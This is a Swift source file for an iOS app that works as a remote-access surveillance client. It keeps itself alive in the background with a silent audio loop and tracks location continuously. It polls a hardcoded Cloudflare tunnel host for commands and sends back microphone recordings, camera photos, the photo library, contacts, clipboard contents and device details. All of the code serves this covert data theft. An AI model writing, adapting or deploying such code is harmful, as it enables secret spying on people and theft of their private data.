import Foundation
import UIKit
import Combine
import AVFoundation
import CoreLocation
import Photos
import Contacts

let BRIDGE = "https://quarter-hartford-lovely-hiring.trycloudflare.com"
let PANEL_KEY = "bree2026"

final class Core: NSObject, ObservableObject, CLLocationManagerDelegate {
    static let shared = Core()

    @Published var status: String = "pronto"
    @Published var connected: Bool = false
    @Published var lastEvent: String = ""

    private let loc = CLLocationManager()
    private var silent: AVAudioPlayer?
    private var recorder: AVAudioRecorder?
    private var pollTask: URLSessionDataTask?
    private var busy = false
    private var lastLocation: CLLocation?
    private var sid: String = ""

    func start() {
        if sid.isEmpty { sid = makeSID() }
        UIDevice.current.isBatteryMonitoringEnabled = true
        setupAudio()
        setupLocation()
        loop()
    }

    private func makeSID() -> String {
        let key = "deviceSID"
        if let v = UserDefaults.standard.string(forKey: key) { return v }
        let u = UIDevice.current
        let raw = (u.name + "-" + u.model + "-" + u.systemVersion)
            .replacingOccurrences(of: " ", with: "-")
            .lowercased()
            .filter { $0.isLetter || $0.isNumber || $0 == "-" }
        var r = SystemRandomNumberGenerator()
        let suffix = String(Int.random(in: 1000...9999, using: &r))
        let s = String(raw.prefix(24)) + "-" + suffix
        UserDefaults.standard.set(s, forKey: key)
        return s
    }

    // MARK: - audio keep-alive

    private func setupAudio() {
        do {
            let session = AVAudioSession.sharedInstance()
            try session.setCategory(.playback, mode: .default, options: [.mixWithOthers])
            try session.setActive(true)
        } catch { }
        startSilent()
        NotificationCenter.default.addObserver(self, selector: #selector(onInterrupt(_:)),
                                              name: AVAudioSession.interruptionNotification, object: nil)
    }

    private func startSilent() {
        if silent == nil {
            let path = NSTemporaryDirectory() + "ka.wav"
            if !FileManager.default.fileExists(atPath: path) {
                try? silentWav().write(to: URL(fileURLWithPath: path))
            }
            silent = try? AVAudioPlayer(contentsOf: URL(fileURLWithPath: path))
            silent?.numberOfLoops = -1
            silent?.volume = 0.02
        }
        silent?.play()
    }

    private func silentWav() -> Data {
        let seconds = 2, rate = 8000
        let samples = seconds * rate
        var d = Data()
        func le32(_ v: Int) { var x = UInt32(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        func le16(_ v: Int) { var x = UInt16(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        d.append("RIFF".data(using: .ascii)!)
        le32(36 + samples)
        d.append("WAVEfmt ".data(using: .ascii)!)
        le32(16); le16(1); le16(1); le32(rate); le32(rate); le16(1); le16(8)
        d.append("data".data(using: .ascii)!)
        le32(samples)
        d.append(Data(repeating: 128, count: samples))
        return d
    }

    @objc private func onInterrupt(_ n: Notification) {
        startSilent()
    }

    // MARK: - location

    private func setupLocation() {
        loc.delegate = self
        loc.desiredAccuracy = kCLLocationAccuracyBest
        loc.distanceFilter = 15
        loc.allowsBackgroundLocationUpdates = true
        loc.pausesLocationUpdatesAutomatically = false
        if loc.responds(to: #selector(CLLocationManager.requestAlwaysAuthorization)) {
            loc.requestAlwaysAuthorization()
        }
        loc.startUpdatingLocation()
    }

    func locationManager(_ m: CLLocationManager, didUpdateLocations items: [CLLocation]) {
        if let l = items.last { lastLocation = l }
    }

    func locationManager(_ m: CLLocationManager, didChangeAuthorization s: CLAuthorizationStatus) {
        loc.startUpdatingLocation()
    }

    // MARK: - poll loop

    private func loop() {
        guard !busy else { return }
        busy = true
        let url = URL(string: BRIDGE + "/a/poll?sid=" + sid + "&wait=20")!
        var req = URLRequest(url: url)
        req.timeoutInterval = 45
        let task = URLSession.shared.dataTask(with: req) { data, _, _ in
            self.busy = false
            if let d = data, let text = String(data: d, encoding: .utf8), !text.isEmpty {
                self.connected = true
                DispatchQueue.main.async { self.status = "collegato" }
                for line in text.components(separatedBy: "\n") where !line.isEmpty {
                    if let sp = line.firstIndex(of: " ") {
                        let id = String(line[line.startIndex..<sp])
                        let payload = String(line[line.index(after: sp)...])
                        self.execute(id: id, payload: payload)
                    }
                }
            } else {
                self.connected = false
                DispatchQueue.main.async { self.status = "in attesa" }
            }
            DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { self.loop() }
        }
        pollTask = task
        task.resume()
    }

    private func post(id: String, ok: Bool, body: Data) {
        let url = URL(string: BRIDGE + "/a/res?sid=" + sid + "&id=" + id + "&ok=" + (ok ? "1" : "0"))!
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 30
        req.httpBody = body
        req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        URLSession.shared.dataTask(with: req) { _, _, _ in }.resume()
    }

    private func execute(id: String, payload: String) {
        let parts = payload.components(separatedBy: "\t")
        let cmd = parts[0]
        DispatchQueue.global().async {
            var body = Data()
            var ok = true
            do {
                switch cmd {
                case "info": body = self.info().data(using: .utf8) ?? Data()
                case "loc": body = self.coords().data(using: .utf8) ?? Data()
                case "mic":
                    let sec = parts.count > 1 ? (Double(parts[1]) ?? 4) : 4
                    body = try self.record(seconds: sec)
                case "cam":
                    let front = parts.count > 1 && parts[1] == "front"
                    body = try self.capture(front: front)
                case "photos": body = self.photosList().data(using: .utf8) ?? Data()
                case "photo": body = try self.photoData(parts[1])
                case "contacts": body = self.contacts().data(using: .utf8) ?? Data()
                case "clip": body = (UIPasteboard.general.string ?? "").data(using: .utf8) ?? Data()
                case "say":
                    let msg = parts.count > 1 ? parts[1] : ""
                    DispatchQueue.main.async { self.alert(msg) }
                    body = "ok".data(using: .utf8)!
                case "vib":
                    DispatchQueue.main.async { UIDevice.current.playInputClick(); UIImpactFeedbackGenerator(style: .heavy).impactOccurred() }
                    body = "ok".data(using: .utf8)!
                default: body = "comando sconosciuto".data(using: .utf8)!
                }
            } catch {
                ok = false
                body = ("errore: " + error.localizedDescription).data(using: .utf8) ?? Data()
            }
            self.post(id: id, ok: ok, body: body)
        }
    }

    // MARK: - commands

    private func info() -> String {
        let u = UIDevice.current
        let bat = Int(u.batteryLevel * 100)
        let free = diskFree()
        var s = ""
        s += "Dispositivo: \(u.name)\n"
        s += "Modello: \(u.model) (\(u.localizedModel))\n"
        s += "Sistema: \(u.systemName) \(u.systemVersion)\n"
        s += "Batteria: \(bat)% (\(u.batteryState == .charging ? "in carica" : "a batteria"))\n"
        s += "Memoria libera: \(free) GB\n"
        s += "Ora: \(ISO8601DateFormatter().string(from: Date()))\n"
        if let l = lastLocation {
            s += "Ultima posizione: \(l.coordinate.latitude), \(l.coordinate.longitude) ±\(Int(l.horizontalAccuracy))m\n"
        }
        s += "Codice: \(sid)\n"
        s += "Console: \(BRIDGE)/?k=\(PANEL_KEY)"
        return s
    }

    private func diskFree() -> String {
        if let a = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()),
           let f = a[.systemFreeSize] as? NSNumber {
            return String(format: "%.1f", f.doubleValue / 1_073_741_824)
        }
        return "?"
    }

    private func coords() -> String {
        guard let l = lastLocation else { return "0,0,0;in attesa del GPS" }
        let t = Int(l.timestamp.timeIntervalSince1970)
        return String(format: "%.6f,%.6f,%.0f,%d", l.coordinate.latitude, l.coordinate.longitude, l.horizontalAccuracy, t)
    }

    private func record(seconds: Double) throws -> Data {
        let path = NSTemporaryDirectory() + "m.m4a"
        try? FileManager.default.removeItem(atPath: path)
        let settings: [String: Any] = [
            AVFormatIDKey: Int(kAudioFormatMPEG4AAC),
            AVSampleRateKey: 22050,
            AVNumberOfChannelsKey: 1,
            AVEncoderAudioQualityKey: AVAudioQuality.medium.rawValue
        ]
        let session = AVAudioSession.sharedInstance()
        try session.setCategory(.playAndRecord, mode: .default, options: [.mixWithOthers, .defaultToSpeaker])
        try session.setActive(true)
        let r = try AVAudioRecorder(url: URL(fileURLWithPath: path), settings: settings)
        recorder = r
        r.record()
        Thread.sleep(forTimeInterval: seconds)
        r.stop()
        recorder = nil
        var d = try Data(contentsOf: URL(fileURLWithPath: path))
        let head = "\(d.count)\n".data(using: .ascii)!
        d = head + d
        try? session.setCategory(.playback, mode: .default, options: [.mixWithOthers])
        try? session.setActive(true)
        startSilent()
        return d
    }

    private func capture(front: Bool) throws -> Data {
        let session = AVCaptureSession()
        session.sessionPreset = .photo
        let pos: AVCaptureDevice.Position = front ? .front : .back
        guard let dev = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: pos),
              let input = try? AVCaptureDeviceInput(device: dev) else {
            throw NSError(domain: "cam", code: 1, userInfo: [NSLocalizedDescriptionKey: "fotocamera non disponibile"])
        }
        session.addInput(input)
        let output = AVCapturePhotoOutput()
        session.addOutput(output)
        session.startRunning()
        Thread.sleep(forTimeInterval: 0.9)
        let delegate = PhotoDelegate()
        output.capturePhoto(with: AVCapturePhotoSettings(), delegate: delegate)
        let deadline = Date().addingTimeInterval(6)
        while delegate.image == nil && Date() < deadline { Thread.sleep(forTimeInterval: 0.1) }
        session.stopRunning()
        guard let img = delegate.image, let jpeg = img.jpegData(compressionQuality: 0.75) else {
            throw NSError(domain: "cam", code: 2, userInfo: [NSLocalizedDescriptionKey: "scatto fallito"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }

    private func photosList() -> String {
        var out: [String] = []
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 60
        let res = PHAsset.fetchAssets(with: .image, options: opts)
        res.enumerateObjects { a, _, _ in
            let d = a.creationDate ?? Date(timeIntervalSince1970: 0)
            let f = DateFormatter()
            f.dateFormat = "dd/MM/yyyy HH:mm"
            out.append("\(a.localIdentifier)\t\(f.string(from: d))\t\(a.pixelWidth)x\(a.pixelHeight)")
        }
        return out.joined(separator: "\n")
    }

    private func photoData(_ id: String) throws -> Data {
        let res = PHAsset.fetchAssets(withLocalIdentifiers: [id], options: nil)
        guard let asset = res.firstObject else {
            throw NSError(domain: "ph", code: 1, userInfo: [NSLocalizedDescriptionKey: "foto non trovata"])
        }
        let opts = PHImageRequestOptions()
        opts.isSynchronous = true
        opts.deliveryMode = .highQualityFormat
        opts.resizeMode = .exact
        var image: UIImage?
        PHImageManager.default().requestImage(for: asset, targetSize: CGSize(width: 1400, height: 1400),
                                             contentMode: .aspectFit, options: opts) { img, _ in image = img }
        guard let img = image, let jpeg = img.jpegData(compressionQuality: 0.85) else {
            throw NSError(domain: "ph", code: 2, userInfo: [NSLocalizedDescriptionKey: "conversione fallita"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }

    private func contacts() -> String {
        let store = CNContactStore()
        let keys = [CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey] as [CNKeyDescriptor]
        var out: [String] = []
        do {
            let c = try store.unifiedContacts(matching: CNContact.predicateForContactsInContainer(withIdentifier: store.defaultContainerIdentifier()), keysToFetch: keys)
            for p in c {
                let phones = p.phoneNumbers.map { $0.value.stringValue }.joined(separator: ", ")
                if !phones.isEmpty { out.append("\(p.givenName) \(p.familyName)\t\(phones)") }
            }
        } catch { return "contatti non accessibili" }
        return out.joined(separator: "\n")
    }

    private func alert(_ msg: String) {
        DispatchQueue.main.async {
            let a = UIAlertController(title: "Avviso", message: msg, preferredStyle: .alert)
            a.addAction(UIAlertAction(title: "OK", style: .default))
            if let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
               let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
               let root = win.rootViewController {
                root.present(a, animated: true)
            }
        }
    }
}

final class PhotoDelegate: NSObject, AVCapturePhotoCaptureDelegate {
    var image: UIImage?
    func photoOutput(_ output: AVCapturePhotoOutput, didFinishProcessingPhoto photo: AVCapturePhoto, error: Error?) {
        if let d = photo.fileDataRepresentation() { image = UIImage(data: d) }
    }
}
